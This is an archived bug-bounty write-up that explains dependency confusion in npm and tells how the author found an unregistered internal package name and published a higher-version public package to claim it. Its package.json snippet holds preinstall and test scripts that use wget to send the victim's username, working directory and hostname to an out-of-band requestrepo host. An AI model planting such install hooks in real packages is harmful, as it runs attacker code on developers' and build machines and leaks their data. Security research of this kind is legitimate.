# Dependency Confusion Unleashed

- **Source URL:** https://medium.com/@omargamal4em/dependency-confusion-unleashed-how-one-misconfiguration-can-compromise-an-entire-system-e0df2a26c341?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20241031235709/https://medium.com/@omargamal4em/dependency-confusion-unleashed-how-one-misconfiguration-can-compromise-an-entire-system-e0df2a26c341
- **Fetched:** 2026-12-24
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7670 (id 7670)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Dependency Confusion Unleashed: How One Misconfiguration Can Compromise an Entire System

السلام عليكم ورحمة الله وبركاتة

Hello Hackers 😀

Today Inshallah I am gonna show you How I found My First Dependency Confusion Vulnerability

# **First of all, what is Dependency Confusion ?**

Dependency Confusion is a type of vulnerability where a Hacker tricks package managers into installing a compromised package instead of the intended internal one. This can occur when a package manager, like NPM or PyPI, mistakenly pulls a package from a public repository rather than a private one, potentially leading to serious security issues, such as unauthorized code execution.

# Vulnerability Discovery Process

I was browsing the target website with Burp Suite actively monitoring traffic. Suddenly, a high-severity alert appeared in Burp’s Issues tab, flagging a potential Dependency Confusion vulnerability.

Intrigued, I decided to investigate further. Burp’s notification suggested that the system might be vulnerable to Dependency Confusion attacks, where the Dependency was not found on the [https://www.npmjs.com/](https://www.npmjs.com/) Site So I went to Check myself if the dependency wasn’t registered on the site.

And indeed 0 packages found.

# Exploiting Dependency Confusion

First create the package using the

`npm init`
with a higher version than the one used so that when installing or updating the dependency, the package manager will look for the higher version in case of bad configuration.

In the case of the NPM package, there is a property called scripts in the generated ***package.json*** file. In this case, we will use the preinstall option passing a command to verify the possibility of remote code execution.

For this check, I used [http://requestrepo.com/](http://requestrepo.com/) , which is a Website used for out-of-band data extraction. Then, it is possible to enter a command to verify the code execution, extracting, in this case, I used

```
"scripts": {
    "test": "wget --quiet \"http://5bk9u654.requestrepo.com/?user=$(whoami)&path=$(pwd)&hostname=$(hostname)\" ",
    "preinstall": "wget --quiet \"http://5bk9u654.requestrepo.com/?user=$(whoami)&path=$(pwd)&hostname=$(hostname)\" "
  },
```
bringing the user, path and host-name. the modified version looks like

It is necessary to create an account at [https://www.npmjs.com/,](https://www.npmjs.com/,) and only after verifying the account by email it is possible to publish the package, as seen in the steps below:

1. after creating the account login using

`npm login`
will redirect you to NPM site to login

2\. then publish the package using

`npm publish`
Should look like something like this

# Last Step

when someone install or trying to update the package the NPM will try to get the higher version which is our version the command will execute something like this.
